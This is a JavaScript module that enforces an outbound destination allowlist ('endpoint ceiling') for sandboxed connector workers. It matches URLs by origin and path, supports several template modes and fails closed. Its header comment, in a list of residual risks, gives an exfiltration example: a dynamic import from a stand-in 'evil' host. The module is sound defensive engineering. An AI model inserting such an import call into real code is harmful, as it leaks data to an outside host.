// Endpoint ceiling — the seam-side destination control (spec 016-01, ADR-0006).
//
// Threat (ADR-0006): a connector's manifest DECLARES the endpoints it posts to,
// but nothing before this control HELD it to that declaration — a compromised
// chamber could post its `ready` egress to an ATTACKER-CONTROLLED destination
// and the async worker dispatch seam (`core/airlock.js`'s `worker.onmessage` ->
// `fetch(r.url)`) would send it unquestioned. This control flips `declared`
// from advisory to a CEILING: an outbound destination not in the declared set
// is HELD at the seal (fail closed, never a silent drop, never a
// chamber-killing throw — ADR-0006 §Consequences).
//
// Granularity is origin + PATHNAME, with query + fragment DROPPED before
// comparison. TWO match modes, selected PER DECLARED ENDPOINT by the declared
// endpoint's own shape (spec 046-02 AC4):
//   - EXACT (the default, and the ONLY mode before 046-02): the outbound
//     origin+path must EQUAL a declared origin+path. Every query-delimited
//     endpoint (GA4 `/g/collect`, `ccm/collect`, pixel `/tr`, alloy interact)
//     stays here — its path is fixed, its variability lives in the (dropped)
//     query, so exact origin+path is the correct, unweakened ceiling.
//   - SEGMENT-ANCHORED PREFIX (opt-in, 046-02): a declared endpoint whose PATH
//     itself carries a `;`-matrix segment (DoubleClick's Floodlight
//     `ad.doubleclick.net/activity;src=<id>`) admits an outbound whose
//     origin+path is the declared prefix, OR the declared prefix followed by a
//     `;` segment boundary. This is what lets the granted activity beacon
//     through despite the per-request `num`/`ord` CACHEBUSTER that rides its
//     PATH (a matrix-URI beacon has no query to hide the cachebuster in, so an
//     exact match could never hold). It does NOT weaken the ceiling: (a) it is
//     triggered ONLY by a `;` in the DECLARED path — no query-delimited
//     endpoint is affected; (b) the match is anchored from the origin through
//     the full declared identity prefix (`/activity;src=<id>`), so a different
//     origin or path is still held; (c) the `;`-boundary requirement means a
//     src-VALUE extension (`src=00000001` vs declared `src=0000000`) is held —
//     an attacker cannot lengthen a declared value to reach a new destination.
//
// The two granularities themselves:
//   - dropping the query resolves ADR-0006 Kill #4 — a site-configured
//     deploy-time URL legitimately carries tenant/secret query params (GA4's
//     `measurement_id`/`api_secret`, a cluster-hint), and a byte-exact URL
//     match would break on those, or force them into the manifest/disclosure
//     label (a secrets leak). Comparing origin+path keeps the ceiling correct
//     without ever needing to see those values.
//   - comparing the PATH (not just the origin) closes a gap `core/config-
//     integrity.js` (spec 015) does not cover: config-integrity pins a single
//     HOST + a tenant query key, but never inspects the pathname, so a
//     same-host, different-path destination would pass it unheld. This
//     control holds that case.
//
// NAMED RESIDUALS this control does NOT close (016-01 AC8 — stated, not
// hidden):
//   (i) tenant-in-query re-route: because the query is dropped, a compromised
//       chamber posting to the DECLARED origin+path but with an ATTACKER's
//       tenant key (e.g. GA4's `measurement_id`) in the query is ALLOWED by
//       this control — the same-host tenant re-route is `core/
//       config-integrity.js`'s job (spec 015), and is explicitly DEFERRED for
//       GA4 (016-01 AC8i).
//   (ii) dynamic `import()`: a `type:"module"` worker's `await
//       import("https://evil/x")` exfiltrates via the specifier fetch itself —
//       a language-level loader primitive no JS shim (this control included)
//       can withhold. Named by `core/egress-confinement.js` (spec 012-01 AC5)
//       and carried forward here; gated by a worker `connect-src` CSP where
//       the host controls response headers, not by this control.
//
// Vendor-neutral — no connector specifics. Every declared endpoint and every
// outbound URL is a plain string; the caller (e.g. a connector's manifest,
// `core/airlock.js`'s construction-time `endpoints`) supplies both.

/**
 * Reduce a URL to `origin + pathname`, dropping the query string and
 * fragment. `null` on anything that fails to parse — callers must treat that
 * as "cannot verify", never as an implicit allow.
 * @param {string} url
 * @returns {string | null}
 */
export function originPath(url) {
  try {
    const u = new URL(url, "https://airlock.local");
    return u.origin + u.pathname;
  } catch {
    return null;
  }
}

export const HINT_SEGMENT = "{hint}";
// One path segment of lowercase letters and digits (an Edge location hint such as `or2`).
const HINT_PATTERN = "[a-z][a-z0-9]{1,9}";

/**
 * 064-18: a declared endpoint may carry one `{hint}` path segment standing for
 * the Edge location hint (`/ee/or2/v1/interact`). It matches exactly one
 * segment of `[a-z][a-z0-9]{1,9}`; the rest of origin+path stays an exact match.
 * Returns the matcher, or `null` when the declared endpoint has no placeholder.
 * @param {string} endpoint
 * @returns {RegExp | null}
 */
function hintMatcher(endpoint) {
  if (typeof endpoint !== "string" || !endpoint.includes(HINT_SEGMENT)) return null;
  const reduced = originPath(endpoint.split(HINT_SEGMENT).join("__hint__"));
  if (!reduced) return null;
  const escaped = reduced.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
  return new RegExp(`^${escaped.replace("__hint__", HINT_PATTERN)}$`);
}

export const ID_SEGMENT = "{id}";
// ADR-0068: one opaque id, nothing else: no delimiter (`/ ; ? # & %`) can ride in it.
const ID_PATTERN = "[A-Za-z0-9_-]{1,64}";
const ID_TAINT = /\{id|%7Bid/i;

/**
 * ADR-0068: a declared endpoint may end its pathname in one typed `{id}` token
 * (`/ibs:dpid=411&dpuuid={id}`). The literal origin+prefix is escaped and pinned; the token
 * matches only `[A-Za-z0-9_-]{1,64}` to the end of the pathname. A declaration that mentions
 * the token in any other shape (repeated, misplaced, in the query, with `{hint}` or `;`,
 * partial or percent-encoded) is MALFORMED: `{ malformed: true }`, it matches nothing and never
 * falls back to another mode. `null` when the declaration has no token at all.
 * @param {string} endpoint
 * @returns {{ matcher: RegExp | null, malformed: boolean } | null}
 */
function idMatcher(endpoint) {
  if (typeof endpoint !== "string" || !ID_TAINT.test(endpoint)) return null;
  const bad = { matcher: null, malformed: true };
  const prefix = endpoint.slice(0, -ID_SEGMENT.length);
  if (!endpoint.endsWith(ID_SEGMENT) || ID_TAINT.test(prefix) || /[?#;]/.test(endpoint) || endpoint.includes(HINT_SEGMENT) || prefix.includes("__id__")) return bad;
  try {
    const base = new URL(prefix);
    const probe = new URL(`${prefix}__id__`);
    if (probe.origin !== base.origin || !probe.pathname.endsWith("__id__") || probe.pathname === "/__id__" && !prefix.endsWith("/")) return bad;
    const escaped = (probe.origin + probe.pathname.slice(0, -"__id__".length)).replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
    return { matcher: new RegExp(`^${escaped}${ID_PATTERN}$`), malformed: false };
  } catch {
    return bad;
  }
}

/**
 * Check an outbound URL against a connector's declared endpoints, at
 * origin+pathname granularity. FAILS CLOSED on every ambiguous case: an empty
 * declared set, or an unparseable outbound URL, both HOLD — this control
 * never treats "I can't tell" as "allow".
 * @param {string} url the outbound destination a chamber handed to the
 *   dispatch seam
 * @param {readonly string[]} declaredEndpoints the connector's declared
 *   endpoint URLs (as configured — query/fragment, if present, are dropped
 *   here too before comparison)
 * @returns {{ verdict: "allow" | "hold", destination: string | null, reason: string }}
 */
export function checkEndpointCeiling(url, declaredEndpoints) {
  const destination = originPath(url);

  // Partition the declared set by match mode, keyed on the DECLARED endpoint's
  // own shape (a `;` in its origin+path — origins never contain `;`, so this
  // reliably means a `;`-matrix PATH). Exact endpoints keep the strict, unchanged
  // set-membership match; matrix endpoints opt into the segment-anchored prefix.
  const exact = new Set();
  const prefixes = [];
  const hints = [];
  const ids = [];
  for (const endpoint of declaredEndpoints || []) {
    const idm = idMatcher(endpoint);
    if (idm) { if (idm.matcher) ids.push(idm.matcher); continue; }
    const matcher = hintMatcher(endpoint);
    if (matcher) { hints.push(matcher); continue; }
    const reduced = originPath(endpoint);
    if (!reduced) continue;
    if (reduced.includes(";")) prefixes.push(reduced);
    else exact.add(reduced);
  }

  if (exact.size === 0 && prefixes.length === 0 && hints.length === 0 && ids.length === 0) {
    return { verdict: "hold", destination, reason: "endpoint-ceiling: no declared endpoints — fail closed (hold)" };
  }
  if (destination === null) {
    return { verdict: "hold", destination, reason: "endpoint-ceiling: unparseable outbound url — fail closed (hold)" };
  }
  if (exact.has(destination)) {
    return { verdict: "allow", destination, reason: "ok" };
  }
  if (hints.some((re) => re.test(destination)) || ids.some((re) => re.test(destination))) {
    return { verdict: "allow", destination, reason: "ok" };
  }
  // Segment-anchored prefix: the destination is the declared prefix itself, or
  // the declared prefix followed by a `;` (a new matrix segment) — never a bare
  // string startsWith, which would admit a value EXTENSION of the last declared
  // segment (`src=00000001` vs declared `src=0000000`).
  for (const prefix of prefixes) {
    if (destination === prefix || destination.startsWith(`${prefix};`)) {
      return { verdict: "allow", destination, reason: "ok" };
    }
  }
  return {
    verdict: "hold",
    destination,
    reason: `endpoint-ceiling: outbound ${destination} not in declared endpoints — held at the seal`,
  };
}

/**
 * Whether `entry` (a narrowing entry) lies inside the `stock` set, by the same
 * two match modes `checkEndpointCeiling` applies: an exact entry must equal a
 * stock origin+path (or sit under a stock `;` prefix); a `;`-prefix entry must
 * extend a stock `;` prefix at a segment boundary.
 */
function coveredByStock(entry, stock) {
  if (typeof entry !== "string") return false;
  // A typed `{id}` template is covered only by the IDENTICAL stock template; anything else is a widening.
  if (ID_TAINT.test(entry)) return !idMatcher(entry).malformed && stock.includes(entry);
  const reduced = originPath(entry);
  if (!reduced) return false;
  return checkEndpointCeiling(reduced, stock).verdict === "allow";
}

/**
 * 067-04 (ADR-0062 point 7, Owner answer 3): the effective endpoint ceiling.
 * The DEFAULT ceiling is the connector's declared stock destination set
 * (`stock`); a site may NARROW it to a non-empty subset with `narrowing`,
 * never widen it (an out-of-stock or malformed narrowing throws, and an empty
 * one throws rather than silently meaning "no ceiling"). With no stock set
 * (`null`/absent) the caller's `declared` endpoints stay the ceiling and a
 * narrowing is rejected: today's behavior for callers that declare nothing
 * (spec 067 check 8). Pure.
 * @param {{ stock?: readonly string[]|null, narrowing?: readonly string[], declared?: readonly string[] }} input
 * @returns {{ endpoints: readonly string[], narrowed: boolean, fromStock: boolean }}
 */
export function resolveEndpointCeiling({ stock, narrowing, declared } = {}) {
  if (stock !== undefined && stock !== null) {
    if (!Array.isArray(stock) || !stock.length || stock.some((e) => typeof e !== "string" || !originPath(e) || idMatcher(e)?.malformed)) {
      throw new TypeError("stockEndpoints must be a non-empty array of parseable endpoint URLs");
    }
  }
  const base = Array.isArray(stock) ? stock : null;
  if (narrowing === undefined) {
    return { endpoints: base || declared || [], narrowed: false, fromStock: Boolean(base) };
  }
  if (!Array.isArray(narrowing) || !narrowing.length || narrowing.some((n) => typeof n !== "string")) {
    throw new TypeError("endpointNarrowing must be a non-empty array of endpoint URLs");
  }
  if (!base) {
    throw new TypeError("endpointNarrowing requires the connector to declare a stock endpoint set (narrowing can't widen)");
  }
  const outside = narrowing.find((n) => !coveredByStock(n, base));
  if (outside !== undefined) {
    throw new TypeError(`endpointNarrowing entry "${outside}" is outside the connector's stock endpoint set (narrowing can't widen)`);
  }
  return { endpoints: [...narrowing], narrowed: true, fromStock: true };
}
